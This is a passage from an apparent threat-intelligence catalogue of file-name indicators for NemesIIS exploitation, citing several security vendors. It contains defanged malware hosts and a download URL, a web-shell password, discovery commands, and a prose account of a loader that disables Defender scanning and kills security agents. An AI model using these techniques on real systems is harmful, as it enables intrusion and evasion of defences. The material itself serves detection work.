- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): extension of files encrypted by Sorry ransomware.

### `<any>.tmpab`

type: file_name · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): intermediate extension used by Sorry ransomware during encryption.

### `<any>.tmpac`

type: file_name · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): intermediate extension used by Sorry ransomware during encryption.

### `Chrome-2.exe`

type: file_name

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: payload, miner; first-hand, confidence medium; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-12 to 2026-12-13): file in `certutil` download attempts of an XMRig miner bundled with a Go worm that spreads over SSH, PostgreSQL, Docker and ActiveMQ. No payload ran: the first attempts targeted a .NET Framework build that was not on the server and later ones hit another attacker's lock-out.

### `DeviceHealth_marker_<10hex>.txt`

type: file_name · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): marker file of the Sorry loader; folder not stated.; VARIANT: `C:\ProgramData\DeviceHealth_marker_<10hex>.txt` (Huntress, full path)

### `EdgeComponentStaging`

type: file_name · clusters: [C-02](clusters/C-02-etherhiding-python-backdoor.md) (medium)

- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Folder name. Field Effect relays Blackpoint Cyber (Update 10 and IOC table): `1.ps1` from 45.86.68[.]64 delivered XMRig and a Python backdoor staged in a folder of this name, with persistence disguised as Microsoft Edge updates. Huntress reports an embedded Python launched from `%TEMP%\EdgeComponentStaging\` (C-02).; ALSO-LINKED: C-15 low — Blackpoint (relayed) ties this folder to `1.ps1` from 45.86.68[.]64; VARIANT: `%TEMP%\EdgeComponentStaging\` (Huntress, full path)

### `EfsPotato.exe`

type: file_name

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence low; Field Effect relays unnamed researchers (IOC table): public token-impersonation tool (EfsPotato) used after exploitation; a match means the tool, not NemesIIS.

### `GodPotato-NET4.exe`

type: file_name

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: tool; first-hand, confidence medium; Huntress (victim telemetry, one incident): public GodPotato privilege-escalation tool fetched from GitHub with `certutil.exe` and saved as `C:\Windows\Temp\gp.exe`. Update #7 says Huntress Managed AV sees widespread GodPotato use. A match means the public tool, not NemesIIS.
- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: tool; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): public privilege-escalation tool the C-17 operator fetched to victims from its staging port; a match shows the tool, not this operator.

### `HOSTNAME.EXE`

type: file_name · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: tool; first-hand, confidence low; Huntress (victim telemetry): Windows binary that `w3wp.exe` started directly, with no `cmd.exe` in between, in the marker-and-direct-process exploit shape seen on one endpoint. Listed in the IOC CSV with no description; a legitimate Windows binary.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: tool; first-hand, confidence low; Sophos (customer telemetry; report text): vendor spelling `hostname`; one of the most frequent discovery commands (with `whoami`, `systeminfo` and `ipconfig`) that `cmd.exe` ran under `w3wp.exe` in the first, automated post-exploitation activity. A legitimate Windows binary.
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis (endpoint telemetry): vendor spelling `hostname`; run by the WinWatchdog operator (C-10) as `hostname & whoami` before its installer, and by the nms reconnaissance (C-11) one command per request with `whoami`, `set` and `appcmd list sites`. A legitimate Windows binary.
- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: tool; first-hand, confidence low; Microsoft (observed activity; telemetry type not stated): discovery command run from the IIS worker after initial exploitation; vendor spelling `hostname` in the text and `hostname.exe` in its hunting query. Microsoft's hunting query says these commands were observed after exploitation of both CVE-2026-142748 and CVE-2026-105519. A legitimate Windows binary.

### `NMSPLANT<any>.txt`

type: file_name · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): file the tools plant in the web root to test write access, named `NMSPLANT`, the request's random value, then `.txt` (vendor spelling `NMSPLANT<random>.txt`). Requests for it also appear in IIS logs.

### `PrintSpoofer64.exe`

type: file_name

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: tool; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): public privilege-escalation tool the C-17 operator fetched to victims from its staging port; a match shows the tool, not this operator.

### `README.md`

type: file_name · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: ransom_note; first-hand, confidence low; Huntress (sample analysis): ransom note the encryptor writes to directories. A common legitimate file name, so match it only together with other activity; the encryptor itself skips files named `README.md` and `info.txt`. Part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12
- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: ransom_note; first-hand, confidence low; Unit 42 (honeypot: its unpatched Exchange server): name of the ransom note, which contains a qTox contact ID (note SHA-256 c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe). A common legitimate file name; part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: ransom_note; relayed, confidence low; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: ransom notes named `README.md` appeared during encryption. A common legitimate file name (Lupovis's hunt matches it only when `MSBuild.exe` writes it); part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)
- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: ransom_note; relayed, confidence low; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): Sorry ransom note name (part of the C-01 activity, left untagged because the name is generic).

### `RECOVERY INFORMATION.txt`

type: file_name

- [Field Effect (via BleepingComputer)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: ransom_note; relayed, confidence medium; Field Effect relays BleepingComputer (vantage not stated): ransom note of Mallox ransomware run through NemesIIS on 2026-12-09. A Mallox family artifact: a match shows Mallox, not NemesIIS (our note). Update 11 reassigns the note and extension to Weaxor, relaying Sophos, which describes Mallox as Weaxor's precursor; earlier reporting had attributed them to Mallox.; first seen 2026-12-09

### `ROUTE.EXE`

type: file_name · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: tool; first-hand, confidence low; Huntress (victim telemetry): Windows binary seen beneath the loader's `cmd.exe` during discovery (`route print`). Listed in the IOC CSV with no description; a legitimate Windows binary.
- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: tool; first-hand, confidence low; Microsoft (observed activity; telemetry type not stated): `route print` run from the IIS worker after initial exploitation; vendor spelling `route.exe` in its hunting query. Microsoft's hunting query says these commands were observed after exploitation of both CVE-2026-142748 and CVE-2026-105519. A legitimate Windows binary.

### `SvcTelemetry.exe`

type: file_name · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): file Lupovis lists for defenders to look for, with a hash; not described in the text. An innocuous-looking name, so medium (our judgment).

### `SweetPotato.exe`

type: file_name

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence medium; Datadog IOC table: an observed name of the SweetPotato hash `3268f269…`. The name of a public privilege-escalation tool: a match means the tool, not NemesIIS.

### `WDSCLIENTAPI.dll`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence low; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count): DLL of the `WDSEnum.exe` side-load pair. It shares its name with the Windows Deployment Services client library (our note), so generic.

### `WDSEnum.exe`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence low; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count): the program of a side-load pair (`WDSEnum.exe` with `WDSCLIENTAPI.dll`) fetched from greedycat[.]oss-cn-hongkong[.]aliyuncs[.]com. Acronis does not say which file is malicious; in a side-load the executable is usually the legitimate one (our reading), so not marked for blocking.

### `WINMM.dll`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence low; Acronis (sample analysis): name of the WinWatchdog loader; because `winmm.dll` is not on Windows' list of known DLLs, Windows loads the copy in the program's own folder first. A Windows library name, so generic; part of C-10, left untagged.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; first-hand, confidence low; Field Effect (payload retrieval, Variant E): unsigned DLL beside `zoom.exe` in the archive, sharing its name with a Windows system library so the signed program loads it from its own folder. A Windows library name, so generic. Part of the WinWatchdog activity (C-10), left untagged.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): vendor spelling `winmm.dll`; in the label of SHA-1 `ab6d73d1e164515e1edd371380bb06004a881dba`, the DLL that `zoom.exe` side-loads and that decrypts `config_oegzvp.tmp` from `avkiller_2d.zip`. A Windows library name, so generic; part of C-10, left untagged.

### `WinComponent.lnk`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence medium; Acronis (endpoint telemetry): shortcut the WinWatchdog installer puts in the common Startup folder (Field Effect gives the full path).

### `WinRing0x64.sys`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence low; Datadog: the old, validly signed hardware-monitoring driver the XMRig miner installed by MinerMonitor loads to tune low-level CPU settings (bring your own vulnerable driver, in Datadog's words). A legitimate signed driver that miners and monitoring tools ship, so generic (our note).

### `_vti_<6hex>.aspx`

type: file_name · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: webshell; first-hand, confidence medium; Huntress (victim telemetry, some investigations): small keyed webshells dropped after the attacker checked which IIS folders it could write to, in the subfolders `aspnet_client`, `system_web`, `Config` and `App_Start`. They survive patching and IIS restarts.; VARIANT: `_vti_<any>.aspx` (Acronis; the same naming at a different precision, our reading)

### `_vti_<any>.aspx`

type: file_name · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: webshell; first-hand, confidence medium; Acronis (endpoint telemetry): web shells written to web roots after a probe for write access to every virtual host, some holding the password `nmOps7k2x`. Vendor spelling `_vti_<hex>.aspx` (length not given).; VARIANT: `_vti_<6hex>.aspx` (Huntress; the same naming at a different precision, our reading)

### `avkiller_2d.zip`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence medium; Acronis (endpoint telemetry and sample analysis): the WinWatchdog side-load package. The name matches "AVKiller", Sophos's name for an EDR-killer family, but Acronis says neither the techniques nor the indicators match Sophos's published reporting and treats it as a shared label.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: tool; first-hand, confidence medium; Field Effect (victim telemetry and payload retrieval, Variant E): archive of `zoom.exe` (signed), `WINMM.dll` (unsigned, side-loaded) and `config_oegzvp.tmp` (apparently an encrypted payload); a tool that "appears designed" to disable security software.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): label of SHA-1 `543be03d27962f8b8cd57ec5693ffeeb226e62ad`, downloaded from hxxps://179.43.175[.]22[.]nip[.]io/dl/avkiller_2d.zip (URL row note "From telemetry"); the archive of `zoom.exe`, `winmm.dll` and `config_oegzvp.tmp`. Another row's label says the attack chain it starts is "related to EDR killer".

### `b.bat`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence low; Acronis (endpoint telemetry): batch script of the netsrv operator, active from 15:00 UTC on 2026-12-09 (Acronis: "Not assessed" clustering confidence; objective unconfirmed): it stops competing miners (`xmrig.exe`) and several other processes, copies PowerShell to `C:\ProgramData\pwsh.exe` and hides it, adds a Defender exclusion for `C:\ProgramData\netsvc`, downloads `netsrv.exe` into that folder as `netsvc.exe` with a configuration file, then runs two loops: one restarts `netsvc.exe` every five seconds, the other kills every two seconds any process whose name contains "agent" or "edge". A short generic name (our note); part of C-06, left untagged.; first seen 2026-12-09T15:00Z

### `bd.bat`

type: file_name · ⚠ Do not block

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: loader; first-hand, confidence low; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): batch file of the C-17 operator holding one `certutil` download line. A generic name.

### `biont_status.log`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): status log of the Variant E second stage.; VARIANT: `C:\Windows\Temp\biont_status.log` (Acronis, full path)

### `check.txt`

type: file_name · ⚠ Do not block

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: staging_path; relayed, confidence low; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): working file beside the worm binary holding per-target evaluation results. Generic name. Part of the Autohunt worm (C-18); generic, so untagged.

### `config_oegzvp.tmp`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis (sample analysis): encrypted second stage in the side-load package, copied to `%APPDATA%` by the loader; Acronis advises removing the `%APPDATA%` copies once the persistence is gone.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence high; Field Effect (payload retrieval, Variant E): third file in `avkiller_2d.zip`; not an executable and "appears to be" an encrypted payload.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): named in the label of SHA-1 `ab6d73d1e164515e1edd371380bb06004a881dba` as the file that `winmm.dll` decrypts from `avkiller_2d.zip`; no hash given for it.

### `conhost.exe`

type: file_name · ⚠ Do not block

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: payload; first-hand, confidence low; Sophos (customer telemetry; report text): name a Base64-encoded file from 132.243.175[.]158:8008 was decoded to with `certutil` and run, after which the encoded file was deleted (folder not stated). The Windows Console Host's name, so generic; part of the C-16 activity, left untagged.

### `defauIt.aspx`

type: file_name

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: marker; first-hand, confidence high; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-12): name, with a capital I in place of the lowercase l, that the "nms" attack gave the WinSxS `default.aspx` pages the exploit depends on, using a self-deleting scheduled task that took ownership of those WinSxS folders. It locked other attackers out: every later exploit attempt returned HTTP 404 while the server stayed unpatched and compromised.; first seen 2026-12-12

### `dll.exe`

type: file_name · ⚠ Do not block

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: loader; relayed, confidence low; Field Effect relays Microsoft (IOC table, Update 12; Microsoft's updated worm analysis): worm loader file name. Generic name. Part of the Autohunt worm (C-18); generic, so untagged.

### `egress_test.txt`

type: file_name · ⚠ Do not block

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: other; first-hand, confidence low; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): test file the C-17 operator's victims fetched to check outbound access. A generic name.

### `finalnimagent.exe`

type: file_name · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos (customer telemetry; report text): file that `certutil` (or `curl`) downloaded from 132.243.175[.]158:8008 and saved as `iis2.exe`; each command wrote output and errors to files named `o` and `e` in the temporary folder and appended `nemesiis-end` to the output file (the `NEMESIIS-END` output wrapper). Field Effect relays this (row `Field Effect (via Sophos)`).
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis (endpoint telemetry; long tail, not one of its eight clusters; no date or host count): Nim implant from 132.243.175[.]158:8008, saved as `iis2.exe`. Vendor spelling `FinalNimAgent.exe`.
- [Field Effect (via Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect credits Sophos (IOC table; vantage not stated): file `certutil.exe` downloaded and saved as `iis2.exe`.

### `fontdrvhost.exe`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence low; Datadog IOC table: an observed name of two of the Polygon EtherHiding implant hashes (folder not stated). The name of a Windows system binary, so generic (our note).

### `gp.exe`

type: file_name · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: tool; first-hand, confidence low; Huntress IOC CSV, no description; the report (victim telemetry, one incident) names `C:\Windows\Temp\gp.exe` as the saved GodPotato binary. A short generic name.

### `h.aspx`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: webshell; first-hand, confidence low; Acronis (endpoint telemetry): web shell written to a web root. A short generic name (our note).

### `hwa_status.log`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (sandbox detonation and victim telemetry): the second status log the WinWatchdog EDR killer writes; the text places both logs in `C:\Windows\Temp`.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): status log of the Variant E second stage.

### `iis.exe`

type: file_name · ⚠ Do not block

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload; relayed, confidence low; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): worm binary served as `/sys/iis.exe` from the distribution hosts; Field Effect notes no IIS component has this name. Left low and not blockable because the short name is plausible for third-party software (our note). Part of the Autohunt worm (C-18); generic, so untagged.

### `iis2.exe`

type: file_name · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Field Effect (via Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays other vendors (Update 3, without naming them; the IOC table credits Sophos; vantage not stated): name a file fetched with `certutil.exe` was saved as.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos (customer telemetry; report text): name `finalnimagent.exe` was saved as by `certutil` or `curl`, usually run immediately (folder not stated). Field Effect relays this (row `Field Effect (via Sophos)`).
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis (endpoint telemetry; long tail, not one of its eight clusters; no date or host count): name the Nim implant `FinalNimAgent.exe` was saved as (folder not stated).

### `iis2shell.exe`

type: file_name

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence medium; Datadog IOC table (vantage not stated): an observed name of the Polygon EtherHiding implant `c41c842d…` (folder not stated).

### `iisadmin.exe`

type: file_name · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: loader; relayed, confidence medium; Field Effect relays Microsoft (IOC table, Update 12; Microsoft's updated worm analysis): worm loader file name; not a Windows binary (the IIS Admin service name is `IISADMIN`, our note).

### `iisadmin.exe.exe`

type: file_name · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: loader; relayed, confidence medium; Field Effect relays Microsoft (IOC table, Update 12; Microsoft's updated worm analysis): worm loader file name; the doubled extension matches no legitimate Windows component.

### `iisexpress_worker.exe`

type: file_name

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: miner; first-hand, confidence medium; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-13; recovered from a memory dump): XMRig 6.27.0 with its strings renamed to IIS-like names, run from `ASPNET_Cache` by an attacker using what Unit 42 calls "YK" tooling; it connected over TLS to private relays (ports such as 80, 443 and 3000), not public pools.; first seen 2026-12-13

### `install-1.bat`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence low; Datadog: the MinerMonitor and XMRig installer batch file (folder not stated). A generic name (our note); Sophos's IOC CSV lists a file of the same name on 182.255.88[.]100.

### `install.ps1`

type: file_name · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: loader; first-hand, confidence low; Huntress (victim telemetry): PowerShell loader retrieved from 45.39.198[.]18. A common file name on its own. Part of the c05 activity (C-12), left untagged.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence low; Acronis (endpoint telemetry): installer of the c05 operator (Acronis clustering confidence: high). A common file name on its own; part of C-12, left untagged.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; relayed, confidence low; Field Effect relays unnamed researchers (Update 4; vantage not stated) in wording that matches Huntress's report (our reading): a PowerShell loader. A common file name on its own. Part of the c05 activity (C-12), left untagged.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: loader; first-hand, confidence low; Field Effect (victim telemetry; Updates 10 and 11): PowerShell loader from 156.246.93[.]111 that stages a renamed XMRig under `C:\ProgramData\.k-<any>` with an Edge-update-named scheduled task (C-12, possibly related). Left untagged because the name is generic.

### `ip.txt`

type: file_name · ⚠ Do not block

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: staging_path; relayed, confidence low; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): working file beside the worm binary holding downloaded IP allocations. Generic name. Part of the Autohunt worm (C-18); generic, so untagged.

### `jer1.exe`

type: file_name

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence medium; Datadog IOC table: the WinRAR SFX and NSSM coin-miner installer `1f9c4147…` (folder not stated).

### `m15.dll`

type: file_name · ⚠ Do not block

